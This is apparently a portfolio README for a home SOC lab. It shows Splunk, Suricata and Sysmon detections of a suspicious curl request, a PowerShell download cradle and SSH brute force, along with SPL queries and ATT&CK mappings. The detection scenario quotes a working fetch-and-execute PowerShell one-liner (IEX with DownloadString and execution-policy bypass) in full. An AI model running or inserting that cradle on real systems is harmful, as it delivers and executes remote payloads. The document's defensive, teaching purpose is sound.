# 🛡️ Home SOC Lab: Splunk, Suricata & Sysmon Threat Detection

A hands-on Security Operations Center (SOC) home lab built in VMware Workstation. I simulate real attacker techniques from a Kali Linux machine and a Windows 10 endpoint, collect network and host telemetry, and detect and investigate everything in **Splunk Enterprise**, the way a Tier-1/Tier-2 SOC analyst would.

> **Skills shown:** SIEM administration · log onboarding · SPL detection engineering · network IDS (Suricata) · endpoint telemetry (Sysmon) · PowerShell script-block logging · threat hunting · MITRE ATT&CK mapping · alert creation · noise reduction

---

## 📌 Table of Contents
1. [Lab Architecture](#-lab-architecture)
2. [Environment & Tools](#-environment--tools)
3. [Log Sources & Data Volume](#-log-sources--data-volume)
4. [Setup Summary](#-setup-summary)
5. [Attack Scenario 1: Suspicious HTTP Traffic (Suricata + Sysmon correlation)](#-attack-scenario-1--suspicious-http-traffic-suricata--sysmon-correlation)
6. [Attack Scenario 2: PowerShell Download Cradle (Sysmon + Script Block Logging)](#-attack-scenario-2--powershell-download-cradle-sysmon--script-block-logging)
7. [Attack Scenario 3: SSH Brute Force (Linux auth logs)](#-attack-scenario-3--ssh-brute-force-linux-auth-logs)
8. [Detection Summary & MITRE ATT&CK Mapping](#-detection-summary--mitre-attck-mapping)
9. [Challenges & Lessons Learned](#-challenges--lessons-learned)
10. [Future Improvements](#-future-improvements)
11. [Repository Structure](#-repository-structure)

---

## 🏗️ Lab Architecture

```
                         VMware Workstation (192.168.110.0/24)
 ┌───────────────────────────────────────────────────────────────────────────┐
 │                                                                           │
 │  ┌────────────────────┐        attacks / traffic       ┌────────────────┐ │
 │  │ Kali Linux         │ ─────────────────────────────▶ │ Ubuntu Server  │ │
 │  │ 192.168.110.132    │         (SSH brute force)      │ 192.168.110.129│ │
 │  │ Attacker           │                                │ ───────────────│ │
 │  └────────────────────┘                                │ Splunk Enterprise│
 │                                                        │ Suricata (IDS) │ │
 │  ┌────────────────────┐                                │ Test HTTP :8080│ │
 │  │ Windows 10         │  ─── Splunk UF (TCP 9997) ───▶ │ Splunk Web:8000│ │
 │  │ 192.168.110.134    │  Sysmon + PowerShell + WinEvt  └────────────────┘ │
 │  │ Victim endpoint    │                                                   │
 │  │ Sysmon + Splunk UF │                                                   │
 │  └────────────────────┘                                                   │
 └───────────────────────────────────────────────────────────────────────────┘
```

| VM | Role | IP | Key software |
|---|---|---|---|
| Ubuntu Server (`SOC-UBUNTU`) | SIEM + network sensor | 192.168.110.129 | Splunk Enterprise 10.6.1.1, Suricata |
| Windows 10 (`DESKTOP-ATK9U4F`) | Victim endpoint | 192.168.110.134 | Sysmon, Splunk Universal Forwarder |
| Kali Linux | Attacker | 192.168.110.132 | Standard offensive tooling |

---

## 🧰 Environment & Tools

| Tool | Purpose |
|---|---|
| **VMware Workstation** | Virtualization platform for the 3 VMs |
| **Splunk Enterprise** | SIEM: ingestion, search (SPL), alerting |
| **Splunk Universal Forwarder** | Ships Windows logs to Splunk |
| **Suricata** | Network IDS: writes `eve.json` alerts and flow/HTTP metadata |
| **Sysmon** | Detailed Windows telemetry: process creation (EID 1), network connections (EID 3) |
| **PowerShell Script Block Logging** | Captures executed PowerShell content (EID 4104) |
| **Kali Linux** | Attack simulation |

---

## 📊 Log Sources & Data Volume

Splunk `index=main` over a 24-hour window (66,845 events total):

```spl
index=main
| stats count by sourcetype
| sort -count
```

| Sourcetype | Events | What it gives me |
|---|---:|---|
| `suricata:json` | 59,864 | Network alerts, HTTP metadata, flows |
| `XmlWinEventLog:Microsoft-Windows-Sysmon/Operational` | 6,331 | Process creation, network connections |
| `linux_secure` | 229 | SSH / sudo / PAM auth events (`/var/log/auth.log`) |
| `WinEventLog:Security` | 226 | Windows security events |
| `WinEventLog:System` | 101 | System events |
| `WinEventLog:Application` | 75 | Application events |
| `XmlWinEventLog:Microsoft-Windows-PowerShell/Operational` | 19 | PowerShell script block logs (4104) |

📸 `screenshots/scenario3-ssh-bruteforce/02-index-sourcetype-breakdown.png`

---

## ⚙️ Setup Summary

1. **Create 3 VMs** in VMware Workstation on one virtual network (192.168.110.0/24) so they can reach each other.
2. **Ubuntu Server**: install Splunk Enterprise (Web on port 8000, receiving on 9997) and Suricata. Forward `eve.json` and `/var/log/auth.log` into Splunk (`sourcetype=suricata:json`, `sourcetype=linux_secure`).
3. **Windows 10**: install Sysmon with a config file, then install the Splunk Universal Forwarder and point it at `192.168.110.129:9997`.
4. **Enable PowerShell Script Block Logging** on Windows (done via the registry, shown in Scenario 2).
5. **Verify ingestion** with `index=main | stats count by sourcetype`.

Example Universal Forwarder `inputs.conf` (adjust to your own setup):

```ini
[WinEventLog://Security]
disabled = 0

[WinEventLog://System]
disabled = 0

[WinEventLog://Application]
disabled = 0

[WinEventLog://Microsoft-Windows-Sysmon/Operational]
disabled = 0
renderXml = true

[WinEventLog://Microsoft-Windows-PowerShell/Operational]
disabled = 0
renderXml = true
```

Example Suricata custom rule behind the `SOC POLICY HTTP on Non-Standard Port` alert (illustrative; match it to your own rule file):

```
alert http any any -> $HOME_NET !80 (msg:"SOC POLICY HTTP on Non-Standard Port"; flow:to_server,established; sid:1000001; rev:1;)
```

---

## 🔴 Attack Scenario 1: Suspicious HTTP Traffic (Suricata + Sysmon correlation)

**Goal:** Detect HTTP traffic with a suspicious User-Agent on a non-standard port, and tie the *network* alert to the *process* that caused it on the endpoint.

**Simulation:** From the Windows 10 endpoint, PowerShell launched `curl.exe` with a custom User-Agent string to the web listener on the Ubuntu server (port 8080).

### Investigation steps

**1. Triage Suricata policy alerts.** A custom policy signature, *SOC POLICY HTTP on Non-Standard Port*, fired 3,531 times in 24 hours.

```spl
index=main sourcetype=suricata:json event_type=alert
| search alert.signature="*POLICY*"
```

**2. Understand the noise.** A closer look at a 15-second window (77 events) showed the same source (192.168.110.1) hitting 192.168.110.129 over and over. That was my own browser reaching Splunk Web on port 8000, which makes it a **benign, expected false positive** that I'd tune out in production.

```spl
index=main sourcetype=suricata:json event_type=alert earliest=-15 latest=now
| search alert.signature="*POLICY*"
| eval alert_time=_time
| table alert_time src_ip dest_ip alert.signature
```

**3. Pivot to the suspicious port.** Filtering on port 8080 isolated the real activity, with the `EvilUserAgent` user-agent visible in HTTP metadata:

```spl
index=main sourcetype=suricata:json
| search dest_port=8080
| table _time src_ip dest_ip dest_port http.http_user_agent
| sort - _time
```

| Time (UTC) | Source | Destination | Port | User-Agent |
|---|---|---|---|---|
| 2026-11-21 10:00:04 | 192.168.110.134 | 192.168.110.129 | 8080 | `EvilUserAgent` |

**4. Check endpoint network telemetry.** Sysmon Event ID 3 (network connection) on `DESKTOP-ATK9U4F` confirmed what the endpoint was connecting to:

```spl
index=main sourcetype="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational" "<EventID>3</EventID>"
```

**5. Correlate to the process (the key step).** Sysmon Event ID 1 identified *who* made the request:

```spl
index=main sourcetype="XmlWinEventLog:Microsoft-Windows-Sysmon/Operational"
| rex "<Data Name='Image'>(?<Image>[^<]+)</Data>"
| rex "<Data Name='CommandLine'>(?<CommandLine>[^<]+)</Data>"
| rex "<Data Name='ParentImage'>(?<ParentImage>[^<]+)</Data>"
| rex "<Data Name='User'>(?<User>[^<]+)</Data>"
| search CommandLine="*curl*"
| table _time host User Image CommandLine ParentImage
| sort - _time
```

### Findings

| Field | Value |
|---|---|
| Host | `DESKTOP-ATK9U4F` |
| User | `DESKTOP-ATK9U4F\aryan` |
| Process | `C:\Windows\System32\curl.exe` |
| Command line | `curl.exe -A EvilUserAgent http://192.168.110.129:8080/` |
| Parent process | `C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe` |

**Conclusion:** The Suricata network alert and the Sysmon process event matched on time, source IP, destination and User-Agent. This proves the traffic came from a PowerShell-spawned `curl.exe`, a pattern typical of scripted tool transfer or beaconing.

**MITRE ATT&CK:** T1071.001 (Web Protocols), T1059.001 (PowerShell), T1105 (Ingress Tool Transfer)

### 📸 Evidence
| | |
|---|---|
| ![](screenshots/scenario1-network-sysmon/01-suricata-policy-alerts-overview.png) | ![](screenshots/scenario1-network-sysmon/02-suricata-nonstandard-port-alert-table.png) |
| ![](screenshots/scenario1-network-sysmon/03-sysmon-eventid3-network-connections.png) | ![](screenshots/scenario1-network-sysmon/04-suricata-port-8080-evil-user-agent.png) |
| ![](screenshots/scenario1-network-sysmon/05-sysmon-curl-evil-useragent-correlation.png) | |

---

## 🔴 Attack Scenario 2: PowerShell Download Cradle (Sysmon + Script Block Logging)

**Goal:** Detect a PowerShell *download cradle*, a very common malware delivery technique, and increase visibility by enabling Script Block Logging.

**Simulation:** From the Windows 10 endpoint, PowerShell was run with execution-policy bypass to download and execute content from a web server on the Ubuntu VM.

### Investigation steps

**1. Parse Sysmon Process Creation (EID 1).** Sysmon XML was parsed at search time with `rex`:

```spl
index=main host="DESKTOP-ATK9U4F" "<EventID>1</EventID>"
| rex field=_raw "Data Name='Image'>(?<Image>[^<]+)"
| rex field=_raw "Data Name='ParentImage'>(?<ParentImage>[^<]+)"
| rex field=_raw "Data Name='User'>(?<User>[^<]+)"
| rex field=_raw "Data Name='CommandLine'>(?<CommandLine>[^<]+)"
| rex field=_raw "Data Name='ProcessId'>(?<ProcessId>[^<]+)"
| rex field=_raw "Data Name='ParentProcessId'>(?<ParentProcessId>[^<]+)"
| table _time Image ParentImage User CommandLine ProcessId ParentProcessId
| sort -_time
```

**2. Recognize and filter benign noise.** The first results were flooded by `splunk-powershell.exe`, `splunk-regmon.exe`, `splunk-netmon.exe`, `splunk-admon.exe` and `splunk-MonitorNoHandle.exe`. These are child processes of `splunkd.exe`, running as `NT SERVICE\SplunkForwarder`, so they're part of the forwarder itself and not an attack. Learning to identify and exclude this noise (parent = `splunkd.exe`) is essential in real SOC work.

**3. Hunt for the download cradle:**

```spl
index=main host="DESKTOP-ATK9U4F" "<EventID>1</EventID>"
| rex field=_raw "Data Name='Image'>(?<Image>[^<]+)"
| rex field=_raw "Data Name='ParentImage'>(?<ParentImage>[^<]+)"
| rex field=_raw "Data Name='CommandLine'>(?<CommandLine>[^<]+)"
| rex field=_raw "Data Name='User'>(?<User>[^<]+)"
| search Image="*powershell.exe*" CommandLine="*DownloadString*"
| table _time host Image ParentImage CommandLine User
| sort -_time
```

**Detected command line:**

```powershell
powershell.exe -NoProfile -ExecutionPolicy Bypass -Command "IEX (New-Object Net.WebClient).DownloadString('http://192.168.110.129:8080/evilfile')"
```

### Why this is suspicious

| Indicator | Meaning |
|---|---|
| `-ExecutionPolicy Bypass` | Evades PowerShell script restrictions |
| `-NoProfile` | Skips the user's profile, a common stealth flag |
| `IEX` (`Invoke-Expression`) | Executes downloaded content directly in memory |
| `Net.WebClient.DownloadString` | Fetches remote code over HTTP |
| Internal IP on port 8080 | Non-standard port serving a payload |

### Increasing visibility: enabling Script Block Logging (EID 4104)

Sysmon shows *that* PowerShell ran, but not what the script contained. I enabled Script Block Logging via the registry and verified ingestion:

```powershell
reg query "HKLM\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging"
New-Item -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" -Force
New-ItemProperty -Path "HKLM:\SOFTWARE\Policies\Microsoft\Windows\PowerShell\ScriptBlockLogging" `
  -Name "EnableScriptBlockLogging" -Value 1 -PropertyType DWORD -Force

# Ingestion test
powershell.exe -Command "Write-Output '4104 ingestion test'"
```

Then queried the logs in Splunk:

```spl
index=main host="DESKTOP-ATK9U4F" "<EventID>4104</EventID>"
| rex field=_raw "Data Name='ScriptBlockText'>(?<ScriptBlockText>.*?)</Data>"
| table _time ScriptBlockText
| sort -_time
```

Result: the test strings appeared in Splunk. In later runs the **full download cradle** also appeared in the script-block logs, giving two independent evidence sources (process creation + script content) for the same activity.

### Findings

| Field | Value |
|---|---|
| Host / User | `DESKTOP-ATK9U4F` / `DESKTOP-ATK9U4F\aryan` |
| Parent → Child | `powershell.exe` → `powershell.exe` (integrity level: High) |
| Payload source | `http://192.168.110.129:8080/evilfile` |
| Evidence | Sysmon EID 1 + PowerShell EID 4104 |

**MITRE ATT&CK:** T1059.001 (PowerShell), T1105 (Ingress Tool Transfer)

**Recommended response (in a real environment):** isolate the host, collect the downloaded file and hash it, block the destination IP/URL, review the user session and look for persistence, and enable Constrained Language Mode or AppLocker for PowerShell.

### 📸 Evidence
| | |
|---|---|
| ![](screenshots/scenario2-powershell/01-sysmon-eid1-powershell-search.png) | ![](screenshots/scenario2-powershell/02-splunk-forwarder-process-noise.png) |
| ![](screenshots/scenario2-powershell/04-powershell-downloadstring-detection.png) | ![](screenshots/scenario2-powershell/05-process-tree-parent-child-fields.png) |
| ![](screenshots/scenario2-powershell/07-raw-sysmon-event-4104-test.png) | ![](screenshots/scenario2-powershell/08-scriptblock-4104-logging-enabled.png) |
| ![](screenshots/scenario2-powershell/10-scriptblock-4104-download-cradle.png) | ![](screenshots/scenario2-powershell/13-downloadstring-detection-three-events.png) |

More in [`screenshots/scenario2-powershell/`](screenshots/scenario2-powershell/).

---

## 🔴 Attack Scenario 3: SSH Brute Force (Linux auth logs)

**Goal:** Detect repeated SSH login failures against the Ubuntu server and turn the detection into a threshold-based Splunk alert.

**Simulation:** Repeated failed SSH password attempts for the account `soc-test` against `SOC-UBUNTU`, coming from the attacker machine at 192.168.110.132.

### Investigation steps

**1. Review raw auth logs.** Linux auth events (`/var/log/auth.log`) are ingested as `sourcetype=linux_secure`:

```spl
index=main sourcetype=linux_secure
| sort -_time
```

**2. Search for failures.** 8 `Failed password` events were found in a window of about 90 seconds:

```spl
index=main sourcetype=linux_secure "Failed password"
```

**3. Extract fields with regex** to get a clean table of user and source IP:

```spl
index=main sourcetype=linux_secure "Failed password"
| rex "Failed password for (invalid user )?(?<user>\S+) from (?<src_ip>\d{1,3}(?:\.\d{1,3}){3})"
| table _time host user src_ip
| sort _time
```

| Time (UTC) | Host | User | Source IP |
|---|---|---|---|
| 2026-11-28 18:47:29 | SOC-UBUNTU | soc-test | 192.168.110.132 |
| 2026-11-28 18:48:20 | SOC-UBUNTU | soc-test | 192.168.110.132 |
| 2026-11-28 18:48:27 | SOC-UBUNTU | soc-test | 192.168.110.132 |
| 2026-11-28 18:48:32 | SOC-UBUNTU | soc-test | 192.168.110.132 |
| 2026-11-28 18:48:40 | SOC-UBUNTU | soc-test | 192.168.110.132 |
| 2026-11-28 18:48:45 | SOC-UBUNTU | soc-test | 192.168.110.132 |
| 2026-11-28 18:48:51 | SOC-UBUNTU | soc-test | 192.168.110.132 |

(One additional failure at 18:47:55 did not match the extraction pattern, so its user and source fields came back empty. This is a reminder to validate regex coverage against varied log formats.)

**4. Build the brute-force detection.** Bin events into 1-minute buckets per source IP and flag anything above the threshold:

```spl
index=main sourcetype=linux_secure "Failed password"
| rex "Failed password for (invalid user )?(?<user>\S+) from (?<src_ip>\d{1,3}(?:\.\d{1,3}){3})"
| bin _time span=1m
| stats count by _time src_ip
| where count > 5
```

**Result:** `192.168.110.132` generated **6 failed logins in one minute (18:48)**, which crossed the threshold.

**5. Operationalize it as a Splunk Alert** (*Save As → Alert*): name `potential ssh brute force`, scheduled alert, time range last 15 minutes, expiry 24 hours.

### Findings

| Field | Value |
|---|---|
| Attack type | SSH password guessing |
| Source | 192.168.110.132 (Kali) |
| Target | `SOC-UBUNTU`, account `soc-test` |
| Volume | 6 failures within 1 minute |

**MITRE ATT&CK:** T1110.001 (Brute Force: Password Guessing), T1021.004 (Remote Services: SSH)

**Recommended response (in a real environment):** block the source IP, enforce key-based SSH auth, deploy Fail2ban, disable password login for exposed accounts, restrict SSH by source network and enable MFA where possible. Also check whether a *successful* login follows the failures:

```spl
index=main sourcetype=linux_secure ("Failed password" OR "Accepted password")
| rex "(?<outcome>Failed|Accepted) password for (invalid user )?(?<user>\S+) from (?<src_ip>\d{1,3}(?:\.\d{1,3}){3})"
| stats count(eval(outcome="Failed")) AS failures count(eval(outcome="Accepted")) AS successes by src_ip user
| where failures > 5 AND successes > 0
```

### 📸 Evidence
| | |
|---|---|
| ![](screenshots/scenario3-ssh-bruteforce/03-failed-password-events.png) | ![](screenshots/scenario3-ssh-bruteforce/04-rex-field-extraction.png) |
| ![](screenshots/scenario3-ssh-bruteforce/05-failed-password-timeline.png) | ![](screenshots/scenario3-ssh-bruteforce/06-save-as-alert.png) |
| ![](screenshots/scenario3-ssh-bruteforce/07-threshold-detection-brute-force.png) | ![](screenshots/scenario3-ssh-bruteforce/01-linux-secure-auth-log.png) |

---

## 🎯 Detection Summary & MITRE ATT&CK Mapping

| # | Scenario | Data sources | Detection logic | MITRE technique(s) |
|---|---|---|---|---|
| 1 | Suspicious HTTP / custom User-Agent | Suricata + Sysmon EID 1/3 | Port 8080 traffic + `EvilUserAgent` correlated to `curl.exe` spawned by PowerShell | T1071.001, T1059.001, T1105 |
| 2 | PowerShell download cradle | Sysmon EID 1 + PowerShell EID 4104 | `powershell.exe` with `DownloadString` / `IEX` / `-ExecutionPolicy Bypass` | T1059.001, T1105 |
| 3 | SSH brute force | Linux auth.log (`linux_secure`) | More than 5 failed logins per source IP per minute | T1110.001, T1021.004 |

---

## 🧠 Challenges & Lessons Learned

- **Sysmon XML isn't auto-extracted:** I wrote `rex` expressions to pull `Image`, `CommandLine`, `ParentImage`, `User` and `ProcessId` out of raw XML. Without that, detection searches aren't possible.
- **Noise management matters:** Splunk's own forwarder spawns many processes (`splunk-powershell.exe`, etc.), and a Suricata policy rule flagged my own Splunk Web traffic on port 8000. Recognizing known-good activity is as important as finding bad.
- **Telemetry gaps are fixable:** Sysmon alone can't show script content, so I enabled Script Block Logging (EID 4104) and verified it end to end.
- **Correlation beats single alerts:** The strongest finding came from joining a network alert (Suricata) with a process event (Sysmon).
- **Thresholds need tuning:** `count > 5` per minute catches this simulation, but real environments need baselining to avoid false positives. Slow brute-force attempts also need a longer window.
- **Splunk performance:** Searches on large time ranges triggered a Splunk config-initialization warning (`search_startup_config_timeout_ms`), a reminder to size lab VMs appropriately and narrow search windows.

---

## 🚀 Future Improvements

- [ ] Schedule the SSH brute-force alert on a short cron (e.g. `*/5 * * * *`) with email or webhook actions
- [ ] Add Splunk dashboards: failed logins over time, top source IPs, PowerShell activity
- [ ] Add Sysmon-based detections for persistence (registry run keys, scheduled tasks) and credential dumping
- [ ] Add a Windows RDP/SMB brute-force scenario using Security EID 4625
- [ ] Map detections to a Sigma rule set and convert them to SPL
- [ ] Integrate threat intelligence enrichment (IP reputation lookups)
- [ ] Add SOAR-style automation (auto-block IP on alert)

---

## 📁 Repository Structure

```
SOCLAB/
├── README.md
├── screenshots/
│   ├── scenario1-network-sysmon/
│   ├── scenario2-powershell/
│   └── scenario3-ssh-bruteforce/
├── detections/            # (suggested) one .spl file per detection query
└── configs/               # (suggested) inputs.conf, Sysmon config, Suricata rule
```

---

## ⚠️ Disclaimer

This project was built entirely in an **isolated home lab** for learning and defensive security practice. All attack simulations were run against my own virtual machines. Do not run these techniques against systems you do not own or have explicit permission to test.

---

## 👤 Author

**Sahil**, aspiring SOC Analyst. Connect with me on [LinkedIn](https://www.linkedin.com/) · More projects on [GitHub](https://github.com/)
